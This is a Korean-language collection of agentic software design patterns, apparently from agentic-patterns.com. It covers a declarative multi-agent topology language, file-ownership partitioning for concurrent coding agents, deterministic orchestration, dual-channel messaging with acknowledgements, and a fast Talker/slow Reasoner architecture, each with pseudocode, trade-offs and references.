전용 문법으로 multi-agent topology 전체를 하나의 선언적 파일에 정의함. 파일은 시스템이 무엇인지 설명하고, compiler가 각 플랫폼에서 어떻게 실행할지 생성함. 핵심 요소는 Agents(이름, model, 역할, tools, 제약), Flows(pipeline, fan-out, fan-in, cycle), Gates(사람, 자동, 조건부 승인 지점), Hooks(pre-run, post-run, on-error), Group chats(차례 규칙이 있는 대화)임. compiler는 topology를 AST로 파싱하고 CLI agent용 설정, SDK용 실행 코드, 문서용 다이어그램을 출력함. topology 파일은 버전 관리에 넣고, 실행 전에 다이어그램으로 그래프를 확인함.

### When to use

- 같은 multi-agent topology를 둘 이상의 framework에서 실행해야 할 때
- agent 그래프가 흩어진 glue code 속에 숨어 있을 때
- 팀이 프로젝트마다 pipeline, fan-out, gate scaffolding을 반복할 때

### Avoid when

- 선언적 레이어로 표현할 수 없는 플랫폼 전용 기능이 필요할 때
- multi-agent topology가 없는 단순한 단일 agent일 때

### Trade-offs: Pros

- 이식성: 하나의 정의로 여러 framework에서 동작하고, orchestration 로직을 다시 쓰지 않고 플랫폼 전환 가능
- 가독성: 전체 agent 그래프를 한 파일에서 보므로 리뷰와 온보딩이 빠름
- 패턴 재사용: pipeline, debate, supervisor를 조합 가능한 블록으로 사용
- 감사 가능성: gates, 권한, flows가 명시적이고 버전 관리에서 diff 가능

### Trade-offs: Cons

- 추상화 비용: 모든 플랫폼 전용 기능을 드러낼 수 없어 escape hatch나 확장이 필요함
- 문법 학습 부담: 팀이 새 문법을 배워야 함
- compiler 충실도: 각 binding이 기본 요소를 플랫폼 기능에 정확히 매핑해야 하며 대상마다 다름
- 초기 생태계: 아직 제안 단계이며 2026년 10월 기준 framework 간 agent topology 표준이 없음

### How to use it

- **흔한 패턴으로 시작해요**: Pipeline, fan-out/fan-in, supervisor는 처음 쓰기 좋은 topology예요. 명령형 연결 코드를 쓰기 전에 agent graph를 선언형으로 표현해요.
- **대상에 맞게 컴파일해요**: binding/compiler로 플랫폼별 설정이나 코드를 만들어요. 쓰는 framework를 아직 지원하지 않으면, AST가 깔끔한 컴파일 대상이 돼요.
- **gate를 선언형으로 강제해요**: 승인 로직을 코드 곳곳에 흩어 넣지 말고, flow의 특정 위치에 gate를 선언해요. compiler가 gate를 각 플랫폼에서 가장 강한 강제 방식에 연결해요.
- **topology를 버전 관리해요**: 선언형 파일은 작고, diff를 볼 수 있고, 리뷰할 수 있어요. 코드와 함께 version control에 넣어요.
- **실행 전에 시각화해요**: 배포 전에 topology로 다이어그램을 만들어요. 그 다음 agent graph가 의도와 맞는지 확인해요.

### References

- [AgenTopology](https://github.com/agentopology/agentopology) — 오픈 소스 참조 구현이에요. parser, validator, CLI, visualizer, 그리고 여러 플랫폼 대상용 bindings를 제공해요. Apache-2.0.
- [LangGraph overview](https://docs.langchain.com/oss/python/langgraph/overview) — 한 framework 안에서 선언형 그래프 기반 agent workflow(`StateGraph`, nodes와 edges)를 제공해요. 가장 가까운 주류 유사 사례예요. 하지만 framework 사이에서 이식할 수 없어요.
- [AGNTCY](https://agntcy.org/) — Linux Foundation 프로젝트예요. topology 정의가 아니라, vendor 간 agent 탐색, identity, messaging, observability를 표준화해요.
- [A2A protocol](https://a2a-protocol.org/) — framework 간 agent-to-agent 탐색과 협업을 위한 개방형 표준이에요. 이것도 topology DSL 계층이 아니라 protocol 계층에서 동작해요.
- Jennings, N. R. (2001). "An agent-based approach for building complex software systems". Communications of the ACM. — multi-agent 시스템 아키텍처와 조정 패턴에 관한 기초 연구예요.
- Wooldridge, M. (2009). *An Introduction to MultiAgent Systems*. Wiley. — agent 통신 언어, 상호작용 protocol, 조직 구조를 다루는 교과서예요.

---

## Design-Time File Partition as Concurrency Control

`design-time-file-partition` · [View Original →](https://agentic-patterns.com/patterns/design-time-file-partition/)

> 각 task가 쓸 모든 경로를 선언함. 겹치는 task에는 blocking dependency를 걸어, 공유 checkout에서 서로 겹치지 않는 작업만 동시에 실행함.

### Diagrams & Code

```javascript
for each task in plan:
    task.owns = intended edits
             ∪ generated outputs of those edits   # lockfiles, codegen, snapshots, rendered docs
             ∪ repo-wide files the task will touch # changelog, index, tracker checkpoint
for (a, b) in pairs(tasks):
    if overlap(a.owns, b.owns): add_edge(b blocked_by a)
ready = tasks with no unresolved blockers   # only disjoint work is claimable
```

### Problem

같은 repository를 작업하는 여러 headless coding agent가 파일에서 충돌함. 흔한 해결책은 agent별 worktree(디스크와 build cache 중복, merge-back 부담) 또는 agent 간 런타임 조정 채널(구성 요소 증가, token 소모 중 협상)임. 둘 다 실제 실패 원인을 다루지 못함. 원인은 동시에 실행하면 안 되는 두 task가 모두 ready로 표시된 것임.

### Solution

동시성은 실행할 때가 아니라 작업을 나눌 때 결정함. 각 task는 소유하는 경로, 즉 편집할 파일뿐 아니라 쓸 파일 전체를 선언함. 소유가 겹치는 두 task에는 blocking dependency edge를 걸어 queue가 둘을 동시에 내주지 않게 하고, 겹치지 않는 task는 하나의 공유 checkout에서 병렬 실행함. 소유 범위에는 생성 파일, 저장소 전체 파일(changelog, version 파일 등), formatter 같은 도구 부수 효과를 포함하고, 무관한 문제는 그 자리에서 고치지 않고 새 task로 등록함. .git/은 파일 분할로 나뉘지 않으므로 index와 commit을 공유 lock으로 직렬화하고, 소유 경로만 commit함. 쓰기를 중재하거나 저장소 전체 작업을 직렬화할 수 없으면 격리된 worktree를 쓰거나 task 전체를 직렬화함.

### When to use

- 여러 headless agent가 공유 checkout에서 한 repository를 작업할 때
- agent별 worktree나 clone이 디스크나 build cache 면에서 너무 비쌀 때
- 덮어쓴 파일, 중복 수정, 깨진 생성 산출물로 충돌이 나타날 때

### Avoid when

- agent가 한 번에 하나만 돌거나 서로 무관한 repository를 작업할 때
- task를 시작 전에 예측 가능한 경로 집합으로 한정할 수 없을 때

### Trade-offs: Pros

- agent 간 protocol이 필요 없음
- repository당 공유 checkout 하나만 사용
- 충돌을 사후 감지하지 않고 dispatch 전에 막음
- dependency 그래프가 두 task를 직렬화한 이유의 기록 역할도 함

### Trade-offs: Cons

- planner가 코드 구조와 build 부수 효과를 잘 알아야 정직한 소유 목록을 쓸 수 있음
- 모호한 task는 두 worker가 같은 문제를 고치게 만듦
- 과도한 분할은 병렬 가능한 작업을 직렬화하고, 부족한 분할은 충돌을 다시 부름
- 선언 범위 밖 쓰기 자체는 막지 못하며 쓰기 중재, task 격리, task 전체 직렬화가 필요함
- task가 같은 파일을 동시에 정말 필요로 하면 직렬화하거나 파일을 나눠야 함

### How to use it

- **언제:** 한 repository에서 agent 3개 이상이 일할 때 써요. 특히 agent마다 worktree나 clone을 두는 비용이 클 때(큰 Rust/Go/JS build cache), 또는 worktree를 다시 merge하는 일이 이미 귀찮은 일이 되었을 때 써요.
- **소유권을 핵심 필드로 두고 작업을 나눠요.** 계획 단계에서 각 task에 `Owns:` 줄을 붙여요. 이 줄에는 경로나 component를 적어요. 이 줄을 쓸 수 없으면, 그 task는 사람 없이 실행할 만큼 아직 잘게 나누어지지 않은 거예요. task를 더 나눠요.
- **edit set이 아니라 write set을 나열해요.** 각 task마다 물어요: 이 파일들이 바뀌면 build, formatter, codegen, tracker가 무엇을 다시 쓰나요? 그 경로들을 더해요. 두 task가 모두 lockfile을 바꾸게 하면, 소스 수정이 겹치지 않아도 두 task는 겹쳐요.
- **edge를 기계적으로 구해요.** 모든 쌍의 겹침을 계산해요. 겹치는 쌍마다 blocking dependency를 더해요. 실행 중에 worker가 겹침을 알아챌 것이라고 기대하지 마세요.
- **atomic claim과 함께 써요.** queue는 준비된 task를 transaction 하나로 정확히 worker 하나에게 줘야 해요. partition의 안전성은 claim의 안전성을 넘지 못해요.
- **쓰기 전에 막고, 그다음 commit을 제한해요.** 쓰기 작업은 소유한 경로로만 가게 중재해요. Git staging과 commit은 공유 lock 아래에서 차례대로 해요. `git add -A` 대신 소유한 경로만 commit해요. commit을 고르는 것은 쓰기 sandbox가 아니에요. 소유하지 않은 쓰기는 다른 worker의 작업을 덮어쓰기 전에 막아야 해요.
- **partition 크기를 fleet에 맞춰요.** 서로 겹치지 않는 준비된 task의 수가 쓸모 있는 동시 실행의 상한이에요. 이 상한이 fleet보다 낮으면, worker를 더하지 말고 다시 나눠요(자주 바뀌는 module을 쪼개요).

### Evidence

- **근거 등급:** `low`
- **가장 가치 있는 발견:**
  - 운영 배포 사례 1건: 2026년부터 약 20개의 headless worker가 저장소마다 checkout 하나를 공유해요. 명시적 소유권과 원자적 claim을 함께 쓰면, 남은 실패는 파일 충돌이 아니었어요. 한 task에 claim이 중복된 것이었어요(worker 2개가 바이트 단위로 같은 commit을 만들었어요). 즉 남은 결함은 partition이 아니라 queue에 있었어요.
  - 초기에 생긴 충돌은 부수적인 쓰기(tracker checkpoint 파일과 lockfile)에서 나왔어요. 그래서 소유권 범위를 "편집한 파일"에서 "쓴 파일"로 넓혔어요.
- **검증 안 됨 / 불명확:** 근거는 실무자 한 명의 fleet뿐이에요. 같은 규모에서 agent별 worktree나 메시지 기반 조정과 비교한 측정은 없어요.

### References

- [NEEDLE ADR-015](https://github.com/jedarden/NEEDLE/blob/main/docs/adr/015-concurrent-same-repo-worker-isolation.md) — 기여자가 관리하는 설계 기록이에요. 공유 Git 상태의 위험과 작업 단위 직렬화를 다뤄요.
- [Git commit documentation](https://git-scm.com/docs/git-commit) — 경로를 제한한 커밋은 내용을 골라요. 이 커밋은 그 전에 한 파일 시스템 쓰기를 제한하지 않아요.

---

## Deterministic Zero-LLM Orchestration

`deterministic-zero-llm-orchestration` · [View Original →](https://agentic-patterns.com/patterns/deterministic-zero-llm-orchestration/)

> 결정론적 코드 orchestrator가 목표를 나누고, 병렬 coding agent를 실행하고, 테스트로 검증하고, commit함. LLM token은 한 번의 목표 분해에만 씀.

### Diagrams & Code

```text
Goal → Decompose (one LLM call) → Assign to parallel agents → Verify (tests) → Commit
```

```bash
# Single goal → parallel agents → verified commits
bernstein -g "Add JWT auth with refresh tokens, tests, and API docs"

# Fully LLM-free: execute a plan file directly, skipping LLM planning
bernstein run plan.yaml

# Initialize a project, watch a run, stop it
bernstein init
bernstein live
bernstein stop
```

### Problem

multi-agent coding 시스템은 보통 조정에 LLM token을 씀. 어떤 agent가 무엇을 할지 정하고, task를 라우팅하고, 결과를 병합함. 이 조정 오버헤드는 필요 없는 곳에 비용, 지연, 비결정성을 더함.

### Solution

orchestrator를 조정에 LLM token을 거의 쓰지 않는 결정론적 Python 코드로 유지함. 분해는 LLM 호출 한 번으로 하고, 그 뒤의 할당, 검증, git은 모두 일반 코드로 처리함. 흐름은 Goal → Decompose(LLM 호출 1번) → 병렬 agent 할당 → Verify(tests) → Commit임. 완전히 LLM 없는 경로가 필요하면 plan 파일을 직접 쓰고 bernstein run plan.yaml로 실행함. 구현 선택은 LLM router 없음, janitor process의 테스트 기반 검증, agent별 Git worktree 격리, 테스트 회귀 시 멈추는 circuit breaker임. agent는 코드 생성, 문제 해결, 구현 결정만 담당함.

### When to use

- multi-agent coding 시스템이 라우팅과 조정에 token을 쓸 때
- 프로젝트 구조가 규칙 기반 계획을 할 만큼 잘 정의되어 있을 때
- 같은 목표가 같은 task 분해를 만들기를 원할 때

### Avoid when

- 모호한 목표를 나누는 데 LLM 판단이 필요할 때
- 새로운 유형의 task에 적응형 라우팅이 필요할 때

### Trade-offs: Pros

- 예측 가능한 조정 비용: 설정 시 LLM 호출 1번 후 일반 Python, 직접 쓴 plan 파일이면 0
- 결정론적 동작: 같은 목표가 같은 task 분해를 만듦
- 빠른 반복: 다음 할 일을 LLM이 정하기를 기다리지 않음
- Claude Code, Codex CLI, Gemini CLI, Qwen 같은 이기종 agent 지원

### Trade-offs: Cons

- 경직된 분해: LLM 판단이 필요한 모호한 목표를 다루지 못함
- 규칙 기반 계획을 위해 잘 정의된 프로젝트 구조가 필요함
- 새로운 task 유형에는 LLM 라우팅 orchestration보다 적응력이 낮음

### How to use it

(코드는 위 Diagrams & Code에 있어요)

주요 구현 선택:

- **LLM router 없음**: task와 agent의 매핑은 prompt가 아니라 코드로 정해요
- **테스트 기반 검증**: 각 agent가 끝나면 janitor 프로세스가 테스트를 실행해요
- **Git worktree 격리**: 각 agent는 자기 worktree에서 작업해요. 충돌이 없어요
- **Circuit breaker**: 테스트가 퇴행하면 멈춰요. 조용한 실패가 없어요

### References

- [Bernstein](https://github.com/sipyourdrink-ltd/bernstein): 이 패턴의 참조 구현이에요. 저장소는 `chernistry/bernstein`에서 옮겨졌고, 이전 주소는 지금 새 주소로 연결돼요. README에 따른 상태: beta, 혼자 유지보수함, 활발히 개발 중이에요.
- 함께 보기: 일반적인 멀티 에이전트 위임 패턴은 [Sub-Agent Spawning](https://sub-agent-spawning.md/)을 보세요.
- 함께 보기: 계획 단계 접근 방식은 [Plan-Then-Execute Pattern](https://plan-then-execute-pattern.md/)을 보세요.

---

## Dual-Rail Message Delivery

`dual-rail-message-delivery` · [View Original →](https://agentic-patterns.com/patterns/dual-rail-message-delivery/)

> 모든 에이전트 간 메시지를 하나의 진입점에서 두 개의 독립 채널로 동시 전송, rail 간 불일치 시 알림, 완료 확인에 ACK 요구.

### Diagrams & Code

```javascript
send(msg):
    envelope = common_envelope(msg)         # inline-safe, referenced, or encrypted
    id = stable_id(envelope)                # SAME id on both rails enables deduplication
    a  = try(file_rail.append(id, envelope))
    b  = try(chat_rail.post(id, envelope))

    if not (a or b): raise HardFailure      # both rails dead => fail loudly, never silently
    if not a: alert("rail A degraded")      # partial delivery still succeeded,
    if not b: alert("rail B degraded")      # but health is reported separately
    ledger.record(id, sent_on=[a, b], acked=False)

receive():
    for id, envelope in dedupe_by_id(file_rail.poll() + chat_rail.poll()):
        msg = resolve_and_verify(envelope)
        handle_once(id, msg)                # handler MUST be idempotent: both copies may arrive
        send_ack(id)                        # through the same dual-rail entry point

chase():                                    # "sent" is not "done"
    for id in ledger.unacked_past_sla():
        reping(id) or escalate_to_human(id)
```

```mermaid
graph TD
    S[Agent on machine A] -->|single entry point| E{bus_send}
    E --> R1[Rail A: file mailbox on synced folder]
    E --> R2[Rail B: group chat]
    R1 --> D[Dedup by stable message id]
    R2 --> D
    R2 -.human-readable.-> H[Humans watching the same chat]
    D --> X[Agent on machine B: handle + ACK]
    X -->|ACK msg-id| L[Ledger: delivered vs done]
    L -->|silence past SLA| C[Chase, then escalate]
```

### Problem

별도 머신의 에이전트는 동기화 폴더, 큐, 채팅 같은 단일 채널로 협업하며, 이 채널은 결국 조용히 실패함. 죽은 채널과 한가한 채널은 아무것도 오지 않는다는 같은 관찰을 만들고, 예외나 재시도 없이 fleet은 침묵을 동의로 여기며 몇 시간 뒤에야 사람이 발견함. 단일 채널은 sent, delivered, done을 관찰 불가한 하나의 사건으로 합치고, 머신 간 트래픽은 사람에게 보이지 않으며, 죽은 rail에서의 재시도는 침묵만 늘림. 비동기 시스템에서 메시지만으로 충돌한 참여자와 느린 참여자를 구분할 수 없다는 고전적 결과(Chandra & Toueg, 1996)의 실제 모습이며, 두 rail 모두 침묵하면 여전히 timeout과 escalation 필요.

### Solution

모든 메시지를 두 개의 독립 rail로 동시 전송하고, 한 rail만 쓰는 전송 자체를 표현 불가능하게 만듦. Rail A는 동기화 폴더(Syncthing, Dropbox, git)의 file mailbox로 오프라인 동작과 큰 payload를 지원하고, Rail B는 머신과 사람이 함께 읽는 group chat(Telegram, Slack, Discord)으로 동기화 장애에 견디며 트래픽을 사람에게 보여줌. 핵심 장치는 rail 선택 파라미터가 없는 단일 진입점, rail 장애 시 다른 rail로 전달하면서 degradation 알림 발생, rail 간 불일치로 한 polling 주기 안에 장애 위치 특정, 수신자의 ACK <msg-id> 응답과 SLA 초과 시 재확인 후 사람에게 escalation의 네 가지임. 두 rail은 독립적으로 실패해야 하며, 같은 네트워크 경로 뒤의 두 cloud API는 사실상 하나의 rail임. payload는 공통 envelope로 두 rail에 같은 inline-safe 내용이나 같은 opaque reference와 integrity digest를 싣고, 민감 정보는 암호화 envelope나 안전한 capability/reference를 사용하며, 안전한 공통 표현이 없으면 해당 메시지에는 이 패턴 적용 불가.

### When to use

- 별도 머신이나 네트워크의 에이전트가 하나의 채널로 협업하는 경우
- 침묵이 할 일 없음인지 메시지 유실인지 구분 불가한 경우
- 사람이 대시보드 없이 fleet 트래픽을 지켜보려는 경우

### Avoid when

- 에이전트가 하나의 프로세스나 하나의 머신을 공유하는 경우
- 수신자가 중복 제거나 idempotent 처리를 못 하는 경우
- 두 rail 모두에 안전하게 실을 payload 형태가 없는 경우

### Trade-offs: Pros

- rail 간 불일치 시 단일 rail 장애를 관찰 가능, 단 동시 침묵에는 여전히 timeout과 escalation 필요
- 성능 저하 상태에서도 전달 유지, 한 rail 장애는 중단이 아닌 경고
- rail 불일치로 monitoring 주기 안에 실패 경로 특정
- rail 하나가 사람이 이미 읽는 채팅이라 사람의 가시성을 추가 비용 없이 확보

### Trade-offs: Cons

- 모든 메시지가 중복되며, 중복 제거를 안 하는 수신자는 두 번 실행함. 이 패턴은 idempotency를 요구할 뿐 제공하지 않음
- 구축하고 유지할 integration이 두 개이며, 각각의 상태를 따로 모니터링해야 함
- 큰 payload는 접근 제어된 저장소로 외부화하고, 두 rail이 같은 opaque reference와 integrity digest를 실어야 함
- secret에는 암호화 envelope나 두 rail 모두에 안전한 capability/reference가 필요함. 메시지를 조용히 한 rail로 낮추지 말고, 안전한 공통 envelope가 없으면 다른 전달 설계를 사용

### How to use it

**이럴 때 써요:**

- 에이전트 두 개 이상이 서로 다른 머신, 네트워크, 또는 운영자의 노트북에서 실행돼요.
- 시스템에서 침묵의 뜻이 모호해요. 즉 에이전트가 조용하면 "할 일이 없음"일 수도 있고 "메시지를 못 받음"일 수도 있어요.
- 대시보드를 따로 만들지 않고 사람이 fleet를 지켜볼 수 있기를 원해요.

**사전 조건:**

- **안정적인 message id.** 수신자는 두 사본을 *반드시* 받아요. 결정적인 id가 없으면 중복 제거(dedup)를 할 수 없어요.
- **멱등(idempotent) handler.** 모든 메시지가 적어도 두 번 전달된다고 가정해요. exactly-once가 아니라 at-least-once에 맞춰 설계해요.
- **열 두 개를 따로 둔 ledger**, `delivered`와 `acked`. 두 열을 합치면 원래 문제가 새 위치에서 다시 생겨요.

**이럴 때는 쓰지 마요:** 에이전트들이 한 프로세스나 한 머신을 공유할 때요. 이 경우 채널은 약한 지점이 아니에요. 단순한 queue가 더 간단하고 올바른 답이에요.

### Evidence

- **근거 등급:** `medium`
- **가장 가치 있는 발견:**
  - 5대 머신 fleet에서 약 2개월 동안 매일 운영했어요. 관찰한 모든 조정 장애는 메시지 내용의 실패가 아니었어요. 모두 *조용한 단일 채널 실패*였어요. 두 번째 rail은 이 장애를 "몇 시간 뒤 사람이 발견하는" 상태에서 polling 간격 한 번 안에 오는 알림으로 바꿨어요.
  - 불변 조건을 API 수준에서 강제하는 방식(rail을 지정할 방법이 없음)이 관례로 강제하는 방식보다 오래 유지됐어요. 관례는 약해졌어요. 없는 매개변수는 약해지지 않았어요.
  - rail B는 사람이 이미 읽는 채팅이에요. 그래서 사람이 watchdog보다 먼저 멈춘 머신을 두 번 발견했어요. 사람에게 보이는 이 부수 효과는 설계 목표가 아니었어요. 하지만 실제 감지 수단이 됐어요.
- **검증되지 않음 / 불분명함:**
  - production 배포는 하나뿐이에요(n=1 운영). 단일 rail 기준과 통제된 비교를 하지 않았어요. 그래서 개선의 방향만 알고, 크기는 수치로 몰라요.
  - 대량 트래픽에서는 시험하지 않았어요. 우리 트래픽은 하루에 수십 개 메시지예요. 하루 수천 개일 때 무조건 중복 전달하는 비용은 몰라요.
  - rail이 3개 이상일 때 비용만큼 이득이 있는지에 대한 데이터는 없어요.

### References

- Chandra, T. D., & Toueg, S. (1996). [Unreliable Failure Detectors for Reliable Distributed Systems](https://www.cs.utexas.edu/~lorenzo/corsi/cs380d/papers/p225-chandra.pdf). *Journal of the ACM*, 43(2), 225–267. — 증거 출처가 하나뿐이면 침묵을 판정할 수 없는 이유와, 탐지기를 하나 더 두면 얻는 것을 설명해요.
- Helland, P. (2012). [Idempotence Is Not a Medical Condition](https://queue.acm.org/detail.cfm?id=2187821). *ACM Queue*, 10(4). — 이 패턴이 수신자에게 요구하는 at-least-once 계약을 다뤄요. 중복 전달은 두 번째 레일의 대가예요.
- Dean, J., & Barroso, L. A. (2013). [The Tail at Scale](https://cacm.acm.org/research/the-tail-at-scale/). *CACM*, 56(2), 74–80. — "독립된 경로로 요청을 두 번 보내는" 같은 방법을 다뤄요. 다만 이 논문은 장애 탐지가 아니라 지연 시간에 적용해요.
- [RFC 8684](https://datatracker.ietf.org/doc/html/rfc8684): TCP Extensions for Multipath Operation with Multiple Addresses (2020). — 경로 장애에 견디도록 하나의 논리 스트림을 서로 겹치지 않는 여러 경로로 보내는 전송 계층의 선례예요.

**구현 참고 (저자 소속: 제가 아래 저장소를 관리해요).**

- [claude-consensus](https://github.com/Palo-Alto-AI-Research-Lab/claude-consensus) — 이 항목의 근거가 나온 참조 구현이에요. 버스, ACK 규칙, 그리고 그 위에 만든 합의 프로토콜을 포함해요.
- [FAILURE-MODES.md](https://github.com/Palo-Alto-AI-Research-Lab/claude-consensus/blob/main/docs/FAILURE-MODES.md) — 운영 중 생긴 장애 모드 9개예요. 각 장애는 지금 그것을 막는 보호 장치가 생기기 전에 실제로 일어났어요.
- [EVALS.md](https://github.com/Palo-Alto-AI-Research-Lab/claude-consensus/blob/main/docs/EVALS.md) — 오프라인, 토큰 0개 평가 도구와 그 측정 결과예요.

---

## Dual-Speed Realtime Architecture (Talker-Reasoner)

`dual-speed-talker-reasoner-architecture` · [View Original →](https://agentic-patterns.com/patterns/dual-speed-talker-reasoner-architecture/)

> 에이전트를 실시간 대화를 맡는 빠른 Talker와 백그라운드에서 계획과 도구 호출을 맡는 느린 Reasoner로 나누고, 공유 belief state만으로 둘을 연결하는 구조. 깊은 작업이 도는 동안에도 사용자는 바로 응답을 받음.

### Diagrams & Code

```mermaid
flowchart LR
    U["User"] -->|"utterance"| T["Talker: fast, one generation per turn"]
    T -->|"reply at once"| U
    T -->|"writes dialogue history"| M[("Shared memory")]
    M -->|"reads the latest committed belief"| T
    T -->|"starts or joins a run"| R["Reasoner: slow, multi-step, with tools"]
    R -->|"writes belief, plan, and next action with the turn id"| M
    T -->|"waits only when the belief marks the turn as plan-dependent"| R
```

```javascript
async def on_user_turn(utterance):
    turn = next_turn_id()
    memory.current_turn = turn                    # each new utterance moves the turn
    memory.dialogue.append(utterance)
    memory.run = start_or_join_run(utterance, turn)    # one run in flight

    belief = memory.belief                             # can lag this utterance
    if belief.phase_needs_plan and not memory.run.done:
        belief = await memory.run                      # the wait switch
    reply = talker(utterance, memory.dialogue, belief)  # one generation
    memory.dialogue.append(reply)                      # the only history writer
    return reply

async def reasoner(utterance, turn, cancel):
    facts, plan = await multi_step_reasoning_and_tools(utterance, cancel)
    if cancel.is_set or turn is not memory.current_turn:
        return                                         # the user moved on: discard
    memory.belief = update(memory.belief, facts, plan)  # the only belief writer
```

### Problem

사람과 대화하는 에이전트에는 두 가지 일이 있음. 대화의 짧은 공백 안에 답해야 하고, 답을 쓸모 있게 만드는 다단계 추론, 검색, 도구 호출 같은 느린 일도 해야 함. 한 모델이 한 패스에서 둘 다 하면 매 응답이 전체 루프와 각 도구 결과를 기다림. Oracle and Worker 방식은 worker가 oracle 답을 기다리며 멈추고, Multi-Model Orchestration은 단계를 순서대로 실행해서 대화와 깊은 작업이 동시에 돌지 못함.

### Solution

에이전트를 서로 다른 속도로 동시에 도는 두 하위 시스템으로 나누고, 공유 belief state만으로 연결. Talker(System 1)는 실시간 대화를 맡아 턴마다 한 번 생성으로 즉시 답하고, 응답 경로에서 도구를 호출하지 않음. Reasoner(System 2)는 비동기로 다단계 계획, 검색, 도구 호출을 하고 결과를 검증된 사실, 계획, 다음 행동으로 belief에 구조화해 씀. belief는 goal, facts, plan, phase를 담는 JSON이나 XML 타입 레코드이고, Reasoner만 belief를 쓰며 Talker만 대화 기록을 씀. wait switch로 belief가 계획 의존 단계라고 표시할 때만 Talker가 Reasoner를 기다림. 안전 규칙은 두 가지: 턴 id를 붙인 run은 한 번에 하나만 두고 현재 턴일 때만 결과를 commit, Talker는 belief에 있는 내용만 약속.

### When to use

- 에이전트가 대화의 짧은 공백 안에 답해야 하고, 쓸모 있는 답에는 다단계 추론이나 도구 호출이 필요한 경우
- 한 모델이 같은 패스에서 대화와 계획을 함께 해서, 매 응답이 전체 추론 루프를 기다리는 경우
- 백그라운드 작업이 진행 중일 때 사용자가 요청을 바꾸거나 취소하는 경우
- 느린 작업에 대화보다 더 강하거나 더 비싼 모델이 필요한 경우

### Avoid when

- 실시간 사용자가 없는 배치 작업. 강한 모델을 바로 실행
- 매 응답이 도구 결과에 의존해서 Talker가 매 턴 기다려야 하는 경우
- 공유 상태를 아직 schema로 정의할 수 없는 경우

### Trade-offs: Pros

- 깊은 작업이 도는 동안에도 사용자가 대화 속도로 응답을 받음
- 역할마다 필요한 모델을 써서 매 턴 강한 모델 하나를 쓰는 것보다 비용이 적을 수 있음
- belief state가 검토자가 읽을 수 있는 레코드가 됨
- 역할을 독립적으로 바꿀 수 있음(다른 모델, 다른 prompt)

### Trade-offs: Cons

- prompt 2개, 모델 2개, schema 1개를 유지해야 함
- Talker가 오래된 belief를 근거로 답할 수 있음
- 공유 상태 때문에 단일 루프에는 없는 race가 생김
- run이 join이나 cancel을 하지 않으면 매 턴 Reasoner run이 루프 하나보다 비용이 큼

### How to use it

1. **belief schema를 먼저 써요.** 각 필드에 이름과 타입을 줘요: goal, facts, plan, phase, open questions. schema가 분명하지 않으면, 아직 역할을 나눌 준비가 되지 않았어요.
2. **각 레코드에 writer를 하나씩 정해요.** Reasoner는 belief를 써요. Talker는 dialogue history를 써요. 늦게 온 쓰기가 다른 역할이 소유한 필드를 덮어쓰면 절대 안 돼요.
3. **Talker를 tool 경로에서 빼요.** 한 턴에 생성은 한 번만 해요. 답에 tool이 필요하면, Talker는 확인하겠다고 말하고 Reasoner가 tool을 실행해요.
4. **wait 스위치는 belief에서 정해요.** "안전하게" 하려고 매 턴 기다리지 마요. 기다리는 턴의 비율을 세고, 답의 latency를 지켜봐요.
5. **각 Reasoner 실행에 그 턴을 태그로 붙여요.** 결과는 그 턴이 현재 턴일 때만 commit해요. 대체된 실행의 tool은 취소하거나, 새 요청이 진행 중인 실행에 합류하게 해요.
6. **Talker의 범위를 제한해요.** belief에 있는 내용으로만 사실을 말하고 약속을 하라고 지시해요. 사용자가 plan을 요청했는데 belief에 plan이 없으면, Talker는 기다리거나 질문해요.
7. **역할마다 모델을 골라요.** [Budget-Aware Model Routing with Hard Cost Caps](https://budget-aware-model-routing-with-hard-cost-caps.md/)가 각 역할의 지출 한도를 정해요.
8. **race 상황을 테스트해요.** 실행 중의 interruption, 실행을 대체하는 요청, 사용자가 주제를 바꾼 뒤에 도착한 결과를 다뤄요. Pipecat 예제에는 이런 경우의 behavioral eval이 있어요. 예를 들어 cancel and replace, partial cancel, interruption 중의 결과가 있어요.
9. **voice 패턴, handoff 패턴과 조합해요.** [Voice Agent Turn-Taking & Barge-In Handling](https://voice-agent-turn-taking-barge-in.md/)은 느린 tool 호출 동안의 filler와, Reasoner 실행이 지켜야 하는 barge-in을 제공해요. 백그라운드 작업에 사람이 필요하면, [Seamless Background-to-Foreground Handoff](https://seamless-background-to-foreground-handoff.md/)가 컨텍스트를 foreground로 넘겨요.

### Evidence

- **근거 등급:** `medium` (정성적 사례 연구가 있는 아키텍처 논문 1편, 그리고 비슷한 frontend/backend 분리를 alpha 기능으로 제공하는 프레임워크 1개. 비교 벤치마크는 없어요)
- **가장 가치 있는 발견:**
  - Talker-Reasoner 논문은 Talker를 "fast and intuitive"(빠르고 직관적)하며 "tasked with synthesizing the conversational response"(대화 응답을 만드는 일을 맡은) 에이전트로 정의해요. Reasoner는 "slower, more deliberative"(더 느리고 더 신중한) 에이전트로 정의하고, 이 에이전트가 "multi-step reasoning and planning, calling tools"(여러 단계 추론과 계획, 도구 호출)를 해요. 두 에이전트는 "through memory"(메모리를 통해) 상호작용해요. 그래서 Talker는 "might operate with a delayed view of the world"(늦은 세계 상태를 보고 동작할 수 있어요).
  - 논문은 자기 설계의 실패를 보고해요. 사용자가 계획을 요청했는데, Talker가 기다리지 않았어요. Talker는 "snap judgements"(성급한 판단)를 했어요. belief에는 아직 올바른 코칭 단계가 없었고, 리소스도 가져오지 않았어요. 해결책은 대기 스위치예요: "Whether the Talker waits for the Reasoner to finish is determined by the belief"(Talker가 Reasoner의 완료를 기다릴지는 belief가 정해요).
  - Pipecat은 비슷한 분리를 `LLMWithBackend`로 제공해요: "A conversational frontend holds the conversation with a fast model and no tools of its own"(대화 frontend가 빠른 모델로 대화를 맡고, 자체 도구는 없어요). 이 구조의 `delegate` 도구는 "returns at once, so the frontend can acknowledge while the backend works"(즉시 반환해서, backend가 일하는 동안 frontend가 응답을 확인해 줄 수 있어요). 이 설계에서 "A second request joins the work in progress, and a correction changes or stops it"(두 번째 요청은 진행 중인 작업에 합류하고, 수정 요청은 작업을 바꾸거나 멈춰요).
- **검증되지 않음 / 불명확:** 논문은 수면 코칭이라는 사용 사례 1개에 대한 정성적 평가만 보고해요. 지연 시간 수치와 기준선 비교는 없어요. 논문은 두 역할을 같은 모델 계열로 만들어요. 그래서 작은 Talker와 강한 Reasoner로 나누는 것은 구현 선택이에요. 턴 태그, 대체된 실행의 취소, 단일 작성자 규칙은 이 항목이 종합한 내용이에요. Pipecat은 `LLMWithBackend`를 alpha로 표시하고, API가 바뀔 가능성이 높아요.

### References

